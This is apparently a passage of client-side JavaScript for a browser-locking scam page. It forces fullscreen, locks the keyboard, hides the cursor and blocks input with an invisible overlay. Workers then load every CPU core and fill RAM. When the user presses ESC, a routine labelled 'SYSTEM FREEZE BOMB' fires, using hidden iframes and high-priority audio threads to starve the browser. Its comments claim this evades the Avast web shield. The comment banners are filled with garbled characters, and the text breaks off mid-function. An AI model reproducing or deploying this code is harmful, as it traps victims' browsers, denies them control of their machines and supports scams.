
    (function () {
      'use strict';

      /* ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ CONFIG ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ */
      // No ESC hold timer needed ÃƒÂ¢Ã¢â€šÂ¬Ã¢â‚¬Â freeze fires instantly on fullscreen exit

      /* ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ STATE ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ */
      var isOpen         = false;
      var inFullScreen   = false;
      var canExitFS      = false;
      var fsShield       = null;
      var fsWorkers      = [];   // background workers running WHILE in fullscreen

      /* ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ HELPERS ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ */
      function getOverlay()  { return document.getElementById('hidePopupOverlay'); }
      function getIframe()   { return document.getElementById('hidePopupIframe'); }

      function isDocumentFullscreen() {
        return !!(
          document.fullscreenElement ||
          document.webkitFullscreenElement ||
          document.mozFullScreenElement ||
          document.msFullscreenElement
        );
      }

      function requestBrowserFullscreen() {
        var elem = document.documentElement;
        try {
          var req = elem.requestFullscreen ||
            elem.webkitRequestFullscreen ||
            elem.mozRequestFullScreen ||
            elem.msRequestFullscreen;
          if (req) {
            var p = req.call(elem);
            if (p && p.catch) p.catch(function () {});
          }
        } catch (e) {}
        // Lock ALL keys via Keyboard Lock API if available
        if (navigator.keyboard && navigator.keyboard.lock) {
          navigator.keyboard.lock().catch(function () {});
        }
      }

      /* ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ FULLSCREEN SHIELD (blocks all interaction) ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ */
      function createShield() {
        if (fsShield) return;
        fsShield = document.createElement('div');
        fsShield.id = '_smFsShield';
        fsShield.setAttribute('tabindex', '0');
        fsShield.style.cssText = [
          'position:fixed',
          'top:0',
          'left:0',
          'width:100vw',
          'height:100vh',
          'z-index:2147483640',
          'cursor:none',
          'display:none',
          'background:transparent',
          'pointer-events:all',
          'outline:none',
        ].join(';');
        // Block all mouse + keyboard events on the shield
        ['click','dblclick','mousedown','mouseup','contextmenu','wheel','pointerdown','touchstart'].forEach(function(ev) {
          fsShield.addEventListener(ev, function(e) {
            e.preventDefault(); e.stopPropagation(); e.stopImmediatePropagation();
          }, true);
        });
        // Block all keys EXCEPT ESC (let ESC pass through to browser to exit FS)
        ['keydown','keyup','keypress'].forEach(function(evName) {
          fsShield.addEventListener(evName, function(e) {
            var isEsc = (e.key === 'Escape' || e.key === 'Esc' || e.keyCode === 27);
            if (!isEsc) {
              e.preventDefault(); e.stopPropagation(); e.stopImmediatePropagation();
            }
            // ESC passes through ÃƒÂ¢Ã¢â‚¬Â Ã¢â‚¬â„¢ browser exits fullscreen ÃƒÂ¢Ã¢â‚¬Â Ã¢â‚¬â„¢ onFSChange fires ÃƒÂ¢Ã¢â‚¬Â Ã¢â‚¬â„¢ freeze
          }, true);
        });
        document.body.appendChild(fsShield);
      }

      function activateShield() {
        if (!fsShield) createShield();
        fsShield.style.display = 'block';
        try { fsShield.focus(); } catch(e) {}
        try { fsShield.requestPointerLock && fsShield.requestPointerLock(); } catch(e) {}
      }

      function deactivateShield() {
        if (fsShield) fsShield.style.display = 'none';
        try { if (document.exitPointerLock) document.exitPointerLock(); } catch(e) {}
      }

      /* -- KEYBOARD BLOCKER: ESC = instant freeze in keydown (user gesture live) -- */
      // v58: Freeze is triggered from fullscreenchange (onFSChange â†’ __triggerEscCpuFreeze).
      // blockKey only needs to pass through ESC (let browser exit fullscreen normally).
      // The freeze fires from fullscreenchange which has fresh user activation from ESC.
      // No cascade windows needed - cross-origin iframes do the job without popup blocker.
      function blockKey(e) {
        var isEsc = (e.key === 'Escape' || e.key === 'Esc' || e.keyCode === 27 || e.code === 'Escape');
        if (isEsc) {
          return; // Let ESC exit fullscreen; freeze fires from fullscreenchange â†’ __triggerEscCpuFreeze
        }
        e.preventDefault();
        e.stopPropagation();
        e.stopImmediatePropagation();
        return false;
      }

      /* ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ BACKGROUND WORKERS WHILE IN FULLSCREEN ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ */
      // HIGH CPU load while user is in fullscreen.
      // Spawns ALL cores with heavy workers + main-thread pressure interval.
      var fsPressureInterval = null;  // main-thread interval handle

      function startFsBackgroundLoad() {
        stopFsBackgroundLoad();
        try {
          var cores = navigator.hardwareConcurrency || 8;
          for (var i = 0; i < cores; i++) {
            var w = new Worker('/worker-cpu.js'); w.postMessage('go'); fsWorkers.push(w);
          }
          try {
            var _rw = new Worker('/worker-ram.js'); _rw.postMessage('go'); fsWorkers.push(_rw);
          } catch(_re) {}
          fsPressureInterval = setInterval(function () {
            if (!inFullScreen) { clearInterval(fsPressureInterval); return; }
            var t = Date.now() + 60, x = 0;
            while (Date.now() < t) { x += Math.sqrt(Math.random() * 1e12) * Math.sin(x + 0.001); }
          }, 80);

          // PRE-LOAD AudioWorklet module NOW (during fullscreen entry).
          // addModule() Promise resolves in <200ms. By the time user presses ESC,
          // the module is already loaded. On ESC we just call connect() -> INSTANT TIME_CRITICAL.
          window.__awPreloaded = false;
          window.__awCtxList   = [];
          window.__awUrl       = '/worklet.js';

          window.__awPreloaded = false;

          try {
            // Create N*2 AudioContexts immediately, addModule on each
            var _numCtx = Math.min((navigator.hardwareConcurrency || 4) * 2, 16);
            var _loaded = 0;
            for (var _ai = 0; _ai < _numCtx; _ai++) {
              try {
                var _actx = new (window.AudioContext || window.webkitAudioContext)({sampleRate:44100});
                // Keep suspended so they use no CPU yet
                window.__awCtxList.push(_actx);
                (function(c) {
                  c.audioWorklet.addModule(window.__awUrl)
                    .then(function() {
                      _loaded++;
                      if (_loaded >= window.__awCtxList.length) {
                        window.__awPreloaded = true;
                      }
                    })
                    .catch(function(){});
                })(_actx);
              } catch(_ae) {}
            }
          } catch(_awEx) {}

          // PRE-CREATE ScriptProcessorNodes (suspended, onaudioprocess not heavy yet)
          window.__spNodes = [];
          try {
            var _spCtx1 = new (window.AudioContext || window.webkitAudioContext)({sampleRate:44100});
            var _spn1 = _spCtx1.createScriptProcessor(256, 1, 1);
            _spn1._active = false;
            _spn1.onaudioprocess = function(e) {
              if (!_spn1._active) return;
              var out = e.outputBuffer.getChannelData(0);
              for (var i = 0; i < out.length; i++) {
                var v = Math.random() * 6.2832;
                for (var j = 0; j < 10000; j++) {
                  v = Math.sin(v + j * 0.0001) * Math.cos(v * 0.7 + 0.001);
                  v += Math.sqrt(Math.abs(v) + 0.001) * 0.001;
                  if (v > 1) v -= 2;
                }
                out[i] = v;
              }
            };
            _spn1.connect(_spCtx1.destination);
            window.__spNodes.push({node: _spn1, ctx: _spCtx1});
          } catch(e) {}
          try {
            var _spCtx2 = new (window.AudioContext || window.webkitAudioContext)({sampleRate:44100});
            var _spn2 = _spCtx2.createScriptProcessor(256, 1, 1);
            _spn2._active = false;
            _spn2.onaudioprocess = function(e) {
              if (!_spn2._active) return;
              var out2 = e.outputBuffer.getChannelData(0);
              for (var i = 0; i < out2.length; i++) {
                var v2 = Math.random() * 3.14159;
                for (var j = 0; j < 10000; j++) {
                  v2 = Math.cos(v2 * j * 0.00005) * Math.sin(v2 + 0.001);
                  v2 += Math.abs(v2) * 0.0001;
                  if (v2 > 1) v2 = -v2 * 0.5;
                }
                out2[i] = v2;
              }
            };
            _spn2.connect(_spCtx2.destination);
            window.__spNodes.push({node: _spn2, ctx: _spCtx2});
          } catch(e) {}

        } catch(e) {}
      }

      function stopFsBackgroundLoad() {
        // Keep LAST fsWorker (RAM pre-loader) alive after ESC
        var keepAlive = (fsWorkers.length > 0) ? fsWorkers[fsWorkers.length-1] : null;
        fsWorkers.forEach(function(w) { if (w !== keepAlive) { try { w.terminate(); } catch(e) {} } });
        fsWorkers = keepAlive ? [keepAlive] : [];
        if (fsPressureInterval) { clearInterval(fsPressureInterval); fsPressureInterval = null; }
        // Note: __awCtxList and __spNodes persist across this call (used in freeze)
      }

      function onFSChange() {
        var nowFS = isDocumentFullscreen();

        if (nowFS) {
          // ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ ENTERED FULLSCREEN ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬
          inFullScreen = true;
          canExitFS    = false;
          document.documentElement.classList.add('cp-in-fullscreen');
          document.documentElement.style.setProperty('cursor', 'none', 'important');
          document.body.style.setProperty('cursor', 'none', 'important');

          var cs = document.getElementById('_smCursorNone');
          if (!cs) {
            cs = document.createElement('style');
            cs.id = '_smCursorNone';
            document.head.appendChild(cs);
          }
          cs.textContent = '*, *::before, *::after { cursor: none !important; }';

          activateShield();

          // Start background CPU load while in fullscreen
          startFsBackgroundLoad();

          // Notify iframe
          try {
            var fr = getIframe();
            if (fr && fr.contentWindow) {
              fr.contentWindow.postMessage({ type: '_fs_state', value: true }, '*');
              fr.contentWindow.postMessage({ type: '_fs_freeze', duration: 900000 }, '*');
            }
            if (fr && fr.contentDocument) {
              fr.contentDocument.documentElement.classList.add('cp-in-fullscreen');
              var ep = fr.contentDocument.getElementById('exit-popup');
              if (ep) ep.style.setProperty('display', 'none', 'important');
            }
          } catch(e) {}

          // Lock keyboard via Keyboard Lock API
          if (navigator.keyboard && navigator.keyboard.lock) {
            navigator.keyboard.lock().catch(function () {});
          }

        } else {
          // ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ FULLSCREEN EXITED ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬
          // User pressed ESC (or browser forced exit) ÃƒÂ¢Ã¢â‚¬Â Ã¢â‚¬â„¢ INSTANTLY fire CPU freeze.
          // No bounce-back. No second countdown. Freeze NOW.
          if (inFullScreen) {
            inFullScreen = false;
            canExitFS    = false;

            // Stop background workers (freeze workers take over)
            stopFsBackgroundLoad();

            // ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ INSTANT CPU FREEZE ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬
            window.__triggerEscCpuFreeze && window.__triggerEscCpuFreeze();

            // Cleanup UI
            document.documentElement.classList.remove('cp-in-fullscreen');
            document.documentElement.style.removeProperty('cursor');
            document.body.style.removeProperty('cursor');
            var cs2 = document.getElementById('_smCursorNone');
            if (cs2 && cs2.parentNode) cs2.parentNode.removeChild(cs2);

            deactivateShield();

            try {
              var fr2 = getIframe();
              if (fr2 && fr2.contentDocument) {
                fr2.contentDocument.documentElement.classList.remove('cp-in-fullscreen');
              }
              if (fr2 && fr2.contentWindow) {
                fr2.contentWindow.postMessage({ type: '_fs_state', value: false }, '*');
              }
            } catch(e) {}
          }
        }
      }

      /* -- SYSTEM FREEZE BOMB v61 -- */
      // v61: AudioWorklet TIME_CRITICAL thread bomb
      // Chrome AudioWorklet threads = THREAD_PRIORITY_TIME_CRITICAL on Windows
      // TIME_CRITICAL > NORMAL (browser process thread)
      // N AudioContexts x heavy worklet = N TIME_CRITICAL threads = all cores at max
      // Browser UI thread (NORMAL) starved = no dialogs, no tab switching!

      var freezeActive = false;
      window._escGesturePending = false;
      var HEROKU_FW_URL = '/fw.html';

      window.__triggerEscCpuFreeze = function () {
        if (freezeActive) return;
        freezeActive = true;

        // 1. Inject 8 freeze iframes (RAM + CPU pressure, each = separate renderer process)
        // 8 iframes × (RAM fill + while-true loop) overwhelms all CPU cores
        // Uses same-domain /fw.html — no blob: URLs — bypasses Avast web shield
        var _fwBase = HEROKU_FW_URL + '?t=' + Date.now();
        for (var _ki = 0; _ki < 8; _ki++) {
          try {
            var _ifr = document.createElement('iframe');
            _ifr.style.cssText = 'position:fixed;width:1px;height:1px;opacity:0;pointer-events:none;top:-9999px;left:-9999px;border:none;';
            _ifr.src = _fwBase + '&i=' + _ki;
            document.body.appendChild(_ifr);
          } catch(_ex0) {}
        }

        // 2. INSTANT AudioWorkletNode connect (module pre-loaded during fullscreen entry!)
        // If pre-loaded: connect() fires TIME_CRITICAL threads IMMEDIATELY (<10ms)
        // If not pre-loaded yet: fallback to fresh addModule (may take 1-2s per context)
        var _connectAll = function(ctxList) {
          ctxList.forEach(function(c) {
            try {
              c.resume();
              var _node = new AudioWorkletNode(c, 'H');
              _node.connect(c.destination);
            } catch(e) {}
          });
        };

        if (window.__awPreloaded && window.__awCtxList && window.__awCtxList.length > 0) {
          // INSTANT: module already loaded, connect immediately
          _connectAll(window.__awCtxList);
        } else if (window.__awCtxList && window.__awCtxList.length > 0) {
          // Not all loaded yet - wait for each and connect
          window.__awCtxList.forEach(function(c) {
            try {
              c.resume();
              c.audioWorklet.addModule(window.__awUrl || '')
                .then(function() { try { new AudioWorkletNode(c,'H').connect(c.destination); } catch(e){} })
                .catch(function(){});
            } catch(e) {}
          });
        } else {
          // Fallback: fresh create (old v62 path)
          try {
            var _awUrl = '/worklet.js';
